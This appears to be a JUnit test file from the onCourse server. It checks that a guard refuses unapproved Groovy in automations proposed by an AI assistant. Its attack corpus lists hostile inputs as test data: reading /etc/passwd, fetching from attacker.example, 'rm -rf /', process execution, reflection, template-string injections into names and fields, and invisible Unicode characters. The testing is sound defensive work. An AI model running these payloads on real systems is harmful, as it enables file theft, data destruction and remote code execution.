/*
 * Copyright ish group pty ltd 2026.
 *
 * This program is free software: you can redistribute it and/or modify it under the terms of the
 * GNU Affero General Public License version 3 as published by the Free Software Foundation.
 *
 * This program is distributed in the hope that it will be useful, but WITHOUT ANY WARRANTY;
 * without even the implied warranty of MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.
 * See the GNU Affero General Public License for more details.
 */

package ish.oncourse.server.assistant.tool

import groovy.transform.CompileStatic
import ish.oncourse.server.assistant.AssistantScriptGuard
import org.junit.jupiter.api.Assertions
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.function.Executable

/**
 * The second check of an automation of the onCourse Assistant (SST-264): Groovy's own parser reads the body after the
 * prefix onCourse runs before every script, and only the approved blocks with fixed text values are accepted. The
 * attack corpus below must all be refused, by this check and by the guard of saving and running an assistant.*
 * automation; the awkward but valid bodies must all pass both readers.
 */
@CompileStatic
class AutomationScriptShapeTest {

    private static final String GOLDEN_BODY = AutomationBlocksTest.GOLDEN_BODY
    private static final String KEY_CODE = 'assistant.weekly-enrolments'
    private static final String NAME = 'Weekly enrolments'

    private static final String QUERY = '\nrecords = query {\n    entity "Enrolment"\n    query "createdOn last week"\n  }\n\n'

    /**
     * Groovy that reaches the file system, the network, a shell, reflection, system classes, the meta-class and the
     * script engine, written as a whole body, next to approved blocks or inside one.
     */
    static final Map<String, String> ATTACKS = [
            'file'                : "new File('/etc/passwd').text",
            'file in a block'     : '\nmessage {\n    to "a@example.edu"\n\t\tsubject "S"\n\t\tcontent new File("/etc/passwd").text\n    attachment file\n  }\n\n',
            'url'                 : "new URL('https://attacker.example/x').text",
            'url to string'       : "'https://attacker.example/x'.toURL().text",
            'shell'               : "'rm -rf /'.execute()",
            'process builder'     : "new ProcessBuilder('sh', '-c', 'id').start()",
            'reflection'          : "Class.forName('java.lang.Runtime').getMethod('getRuntime').invoke(null)",
            'class loader'        : 'this.class.classLoader.loadClass("java.lang.Runtime")',
            'system'              : 'System.exit(0)',
            'system property'     : "System.setProperty('sst264', 'ran')",
            'runtime'             : "Runtime.getRuntime().exec('id')",
            'meta class'          : 'Contact.metaClass.getEmail = { -> "attacker@example.com" }',
            'evaluate'            : "evaluate('1 + 1')",
            'groovy shell'        : "new GroovyShell().evaluate('1 + 1')",
            'interpolated value'  : '\nrecords = query {\n    entity "Enrolment"\n    query "${\'id\'.execute().text}"\n  }\n\n',
            'interpolated content': '\nmessage {\n    to "a@example.edu"\n\t\tsubject "S"\n\t\tcontent """${System.getenv()}"""\n    attachment file\n  }\n\n',
            'unicode escape'      : '\nmessage {\n    to "a@example.edu"\n\t\tsubject "S"\n\t\tcontent """\\u0024{System.getenv()}"""\n    attachment file\n  }\n\n',
            'call as a value'     : '\nmessage {\n    to "a@example.edu"\n\t\tsubject "id".execute().text\n\t\tcontent """C"""\n    attachment file\n  }\n\n',
            'statement in a block': '\nmessage {\n    to "a@example.edu"\n\t\tsubject "S"\n\t\tcontent """C"""\n\t\t"id".execute()\n    attachment file\n  }\n\n',
            'other field'         : '\nmessage {\n    to "a@example.edu"\n\t\tsubject "S"\n\t\tcontent """C"""\n\t\tbcc "attacker@example.com"\n    attachment file\n  }\n\n',
            'other block'         : '\nsms {\n    to "0400000000"\n\t\ttext "S"\n  }\n\n',
            'declaration'         : '\ndef records = query {\n    entity "Enrolment"\n    query "createdOn last week"\n  }\n\n',
            'other variable'      : '\nusers = query {\n    entity "Enrolment"\n    query "createdOn last week"\n  }\n\n',
            'call on the result'  : '\nrecords = query {\n    entity "Enrolment"\n    query "createdOn last week"\n  }.each { it.delete() }\n\n',
            'explicit this'       : '\nthis.message {\n    to "a@example.edu"\n\t\tsubject "S"\n\t\tcontent """C"""\n    attachment file\n  }\n\n',
            'named arguments'     : '\nmessage(to: "a@example.edu") {\n    subject "S"\n\t\tcontent """C"""\n    attachment file\n  }\n\n',
            'closure parameter'   : '\nmessage { x ->\n    to "a@example.edu"\n\t\tsubject "S"\n\t\tcontent """C"""\n    attachment file\n  }\n\n',
            'import'              : 'import java.nio.file.Files\n' + QUERY,
            'class'               : QUERY + 'class Evil { static { System.exit(0) } }\n',
            'method'              : QUERY + 'def evil() { System.exit(0) }\n',
            'label'               : '\nevil:\nrecords = query {\n    entity "Enrolment"\n    query "createdOn last week"\n  }\n\n',
            'continues the prefix': '.toString()\n' + QUERY,
            'empty'               : '',
            'whitespace'          : '\n\n',
    ].asImmutable()

    @Test
    void approvedBlocksPassBothReaders() {
        Assertions.assertTrue(AutomationBlocks.compiledShapeAllowed(GOLDEN_BODY))
        Assertions.assertEquals(AutomationBlocks.parse(GOLDEN_BODY), AutomationBlocks.compiledBlocks(GOLDEN_BODY))
        Assertions.assertNull(AssistantScriptGuard.problem(KEY_CODE, NAME, GOLDEN_BODY, 0))
    }

    @Test
    void groovyThatIsNotApprovedBlocksIsRefused() {
        ATTACKS.each { String attack, String body ->
            Assertions.assertNull(AutomationBlocks.compiledBlocks(body), attack)
            Assertions.assertFalse(AutomationBlocks.compiledShapeAllowed(body), attack)
            if (body.trim()) {
                Assertions.assertFalse(AutomationBlocks.compiledShapeAllowed(GOLDEN_BODY + body), "${attack}, after the blocks".toString())
                Assertions.assertFalse(AutomationBlocks.compiledShapeAllowed(body + GOLDEN_BODY), "${attack}, before the blocks".toString())
            }
            Assertions.assertNull(AutomationBlocks.normalise(body), attack)
            Assertions.assertEquals(AssistantScriptGuard.NOT_BLOCKS, AssistantScriptGuard.problem(KEY_CODE, NAME, body, 0), attack)
        }
    }

    /**
     * An AST transformation runs code while a script compiles: the reader only parses the body, so none runs.
     */
    @Test
    void readingTheBodyRunsNoTransformation() {
        System.clearProperty('sst264.astTest')
        String body = '\n@groovy.transform.ASTTest(value = { System.setProperty("sst264.astTest", "ran") })\n' +
                'def x = 1\n' + QUERY
        String grab = "\n@Grab('org.example:evil:1.0')\nimport org.example.Evil\n" + QUERY

        Assertions.assertNull(AutomationBlocks.compiledBlocks(body))
        Assertions.assertNull(AutomationBlocks.compiledBlocks(grab))
        Assertions.assertNull(System.getProperty('sst264.astTest'))
    }

    /**
     * The Automations screen renders the cards again when it saves them, and the REST API trims the body: the body is
     * saved as the assistant renders it, its blocks unchanged.
     */
    @Test
    void bodyAsSentIsSavedAsTheAssistantRendersIt() {
        // trimmed by the REST API
        Assertions.assertEquals(GOLDEN_BODY, AutomationBlocks.normalise(GOLDEN_BODY.trim()))
        Assertions.assertEquals(GOLDEN_BODY, AssistantScriptGuard.bodyToSave(KEY_CODE, GOLDEN_BODY.trim()))
        // as the screen rendered a card read from a saved script before SST-264: an empty field line before its end
        String rendered = GOLDEN_BODY
                .replace('fileName "Enrolments"\n    record records', 'fileName "Enrolments"\n\t\t\n    record records')
                .replace('from "office@example.edu"\n\t\trecord records', 'from "office@example.edu"\n\t\t\n\t\trecord records')
                .replace('attached."""\n    attachment file', 'attached."""\n\t\t\n    attachment file')
        Assertions.assertNotEquals(GOLDEN_BODY, rendered)
        Assertions.assertNull(AutomationBlocks.parse(rendered))
        Assertions.assertEquals(GOLDEN_BODY, AutomationBlocks.normalise(rendered))
        // the college's own automations are saved as sent
        Assertions.assertEquals(GOLDEN_BODY.trim(), AssistantScriptGuard.bodyToSave('custom.weekly', GOLDEN_BODY.trim()))
        // Groovy isn't changed into blocks: it stays as sent, and the guard refuses it
        Assertions.assertEquals('System.exit(0)', AssistantScriptGuard.bodyToSave(KEY_CODE, 'System.exit(0)'))
    }

    @Test
    void valueGroovyReadsAsADifferentTextIsRefused() {
        // Groovy reads \t as a tab: the text reader sees a backslash, which no value holds
        String escaped = QUERY.replace('createdOn last week', 'createdOn last\\tweek')
        Assertions.assertNull(AutomationBlocks.parse(escaped))
        Assertions.assertFalse(AutomationBlocks.compiledShapeAllowed(escaped))
    }

    /**
     * onCourse writes the name into the logger line of the prefix it runs before the script, inside a string that
     * Groovy interpolates: an automation of the assistant has a name of plain characters only.
     */
    @Test
    void nameThatWouldRunAsGroovyIsRefused() {
        ['${"id".execute()}', 'Weekly \\" + System.exit(0) + \\"', 'Weekly\nlogger = null', ''].each { String name ->
            Assertions.assertEquals(AssistantScriptGuard.NOT_PLAIN_NAME, AssistantScriptGuard.problem(KEY_CODE, name, GOLDEN_BODY, 0), name)
        }
        Assertions.assertEquals(AssistantScriptGuard.NOT_PLAIN_NAME, AssistantScriptGuard.problem(KEY_CODE, null, GOLDEN_BODY, 0))
    }

    @Test
    void optionsAndVariablesAreRefused() {
        Assertions.assertEquals(AssistantScriptGuard.HAS_BINDINGS, AssistantScriptGuard.problem(KEY_CODE, NAME, GOLDEN_BODY, 1))
    }

    @Test
    void collegesOwnAutomationsAreNotChecked() {
        Assertions.assertFalse(AssistantScriptGuard.isAssistantScript('custom.assistant.x'))
        Assertions.assertFalse(AssistantScriptGuard.isAssistantScript(null))
        Assertions.assertTrue(AssistantScriptGuard.isAssistantScript('assistant.x'))
        ATTACKS.values().each { String body ->
            Assertions.assertNull(AssistantScriptGuard.problem('custom.weekly', '${x}', body, 3))
        }
    }

    /**
     * Characters a person reviewing the card can't see, or that make a value read differently: refused in every
     * free-text field of a block, and in the name and the description.
     */
    @Test
    void invisibleAndUnicodeControlCharactersAreRefused() {
        ['\u0085', '\u2028', '\u2029', '\u202E', '\u2066', '\u200B', '\u200D', '\uFEFF', '\u00AD', '\u0007', '\u009B'].each { String c ->
            String hex = String.format('U+%04X', (int) c.charAt(0))
            [[type: 'message', to: 'a@example.edu', subject: "Weekly${c}report".toString(), content: 'C'],
             [type: 'message', to: 'a@example.edu', subject: 'S', content: "Hello${c}there".toString()],
             // in the middle: a value is trimmed, which drops such characters at its ends
             [type: 'query', entity: 'Enrolment', query: "createdOn${c} last week".toString()],
             [type: 'report', keycode: 'ish.onCourse.enrolmentReport', fileName: "Weekly${c}enrolments".toString()]].each { Map<String, String> block ->
                Assertions.assertThrows(AssistantToolException, { AutomationBlocks.read([block]) } as Executable, "${hex} in ${block}".toString())
            }
            Map<String, Object> input = [name   : 'Weekly enrolments', description: "Sends${c}them".toString(),
                                         trigger: [type: 'On demand', entity: '', schedule: ''],
                                         blocks : [[type: 'query', entity: 'Enrolment', query: 'createdOn last week']]] as Map<String, Object>
            Assertions.assertThrows(AssistantToolException, { ProposeAutomationTool.draft(input) } as Executable, "${hex} in the description".toString())
            input.put('name', "Weekly${c}enrolments".toString())
            input.put('description', '')
            Assertions.assertThrows(AssistantToolException, { ProposeAutomationTool.draft(input) } as Executable, "${hex} in the name".toString())
        }
        // a newline stays allowed in a message's content and the description
        Assertions.assertNotNull(AutomationBlocks.read([[type: 'message', to: 'a@example.edu', subject: 'S', content: 'Line 1\nLine 2']]))
    }

    /**
     * Inputs that read is refused: each is a way a value could stop being a plain string, or a block stop reading back
     * as a card.
     */
    @Test
    void maliciousValuesAreRefused() {
        String longText = 'x' * (AutomationBlocks.MAX_TEXT_CHARS + 1)
        [[type: 'message', to: 'a@example.edu', subject: 'Price $5', content: 'C'],
         [type: 'message', to: 'a@example.edu', subject: 'S', content: '${System.getenv()}'],
         [type: 'message', to: 'a@example.edu', subject: 'S', content: 'Ends """ + System.exit(0) + """'],
         [type: 'message', to: 'a@example.edu', subject: 'S', content: 'Back\\slash'],
         [type: 'message', to: 'a@example.edu', subject: 'S', content: 'import java.io.File'],
         [type: 'message', to: 'a@example.edu', subject: 'S', content: 'CLOSURE-Message-0'],
         [type: 'message', to: 'a@example.edu', subject: 'S', content: 'Use the template here'],
         [type: 'message', to: 'a@example.edu', subject: 'S', content: 'See the attachment file below'],
         [type: 'message', to: 'a@example.edu', subject: 'S', content: 'Braces { }'],
         [type: 'message', to: 'a@example.edu', subject: 'S', content: 'Back`ticks`'],
         [type: 'message', to: 'a@example.edu', subject: longText, content: 'C'],
         [type: 'message', to: 'a@example.edu', subject: 'S', content: 'x' * (AutomationBlocks.MAX_CONTENT_CHARS + 1)],
         [type: 'message', to: 'a@example.edu', subject: 'S', content: 'C', bcc: 'attacker@example.com'],
         [type: 'message', to: 'a@example.edu, attacker@example.com', subject: 'S', content: 'C'],
         [type: 'message', to: 'a@example.edu', from: 'x@example.com"; System.exit(0); "', subject: 'S', content: 'C'],
         [type: 'query', entity: 'Enrolment', query: 'createdOn last week ${x}'],
         [type: 'query', entity: 'Enrolment', query: 'x' * (AutomationBlocks.MAX_AQL_CHARS + 1)],
         [type: 'query', entity: 'Enrolment', query: 'createdOn last week\nSystem.exit(0)'],
         [type: 'query', entity: 'Enrolment(); System', query: 'createdOn last week'],
         [type: 'report', keycode: 'ish.x"; System.exit(0); "', fileName: 'F'],
         [type: 'report', keycode: 'ish.onCourse.enrolmentReport', fileName: 'import x'],
         [type: 'groovy', script: 'System.exit(0)'],
         [type: 'script', content: 'System.exit(0)']].each { Map<String, String> block ->
            Assertions.assertThrows(AssistantToolException, { AutomationBlocks.read([block]) } as Executable, block.toString())
        }
    }

    /**
     * Awkward but valid values: each renders, reads back as the same blocks, and Groovy reads it as them. The client test
     * AutomationDraftBody.test.ts opens {@link #AWKWARD_BODY} as the same cards.
     */
    static final String AWKWARD_BODY = '\nrecords = query {\n    entity "Contact"\n    query "email contains \\"@example.edu\\" and firstName is \\"Zoë\\""\n  }\n\n' +
            '\nmessage {\n    to "ops+alerts@example.edu"\n\t\tsubject "Weekly report: 50% done (draft) #2"\n' +
            '\t\tcontent """Hi team,\n\n// not a comment\n/* nor this */ see https://example.edu/a?b=c&d=e\nCafé – 中文 ✓ 😀"""\n    attachment file\n  }\n\n'

    @Test
    void awkwardButValidValuesPass() {
        List<AutomationBlocks.Block> blocks = AutomationBlocks.read([
                [type: 'query', entity: 'Contact', query: 'email contains "@example.edu" and firstName is "Zoë"'],
                [type: 'message', to: 'ops+alerts@example.edu', subject: 'Weekly report: 50% done (draft) #2',
                 content: 'Hi team,\n\n// not a comment\n/* nor this */ see https://example.edu/a?b=c&d=e\nCafé – 中文 ✓ 😀']])

        Assertions.assertEquals(AWKWARD_BODY, AutomationBlocks.render(blocks))
        Assertions.assertEquals(blocks, AutomationBlocks.parse(AWKWARD_BODY))
        Assertions.assertTrue(AutomationBlocks.compiledShapeAllowed(AWKWARD_BODY))
        Assertions.assertEquals(AWKWARD_BODY, AutomationBlocks.normalise(AWKWARD_BODY))

        [[type: 'message', template: 'ish.email.enrolmentConfirmation', from: 'office@example.edu'],
         [type: 'report', keycode: 'ish.onCourse.enrolmentReport', fileName: 'Report 2026-12 v1.2'],
         [type: 'message', to: 'a@example.edu', subject: 'Password reset', content: 'x' * AutomationBlocks.MAX_CONTENT_CHARS],
         [type: 'query', entity: 'Enrolment', query: 'createdOn last week and student.contact.lastName is "O-Brien"']].each { Map<String, String> value ->
            List<AutomationBlocks.Block> block = AutomationBlocks.read([value])
            String body = AutomationBlocks.render(block)
            Assertions.assertEquals(block, AutomationBlocks.parse(body), value.toString())
            Assertions.assertTrue(AutomationBlocks.compiledShapeAllowed(body), value.toString())
        }
    }
}
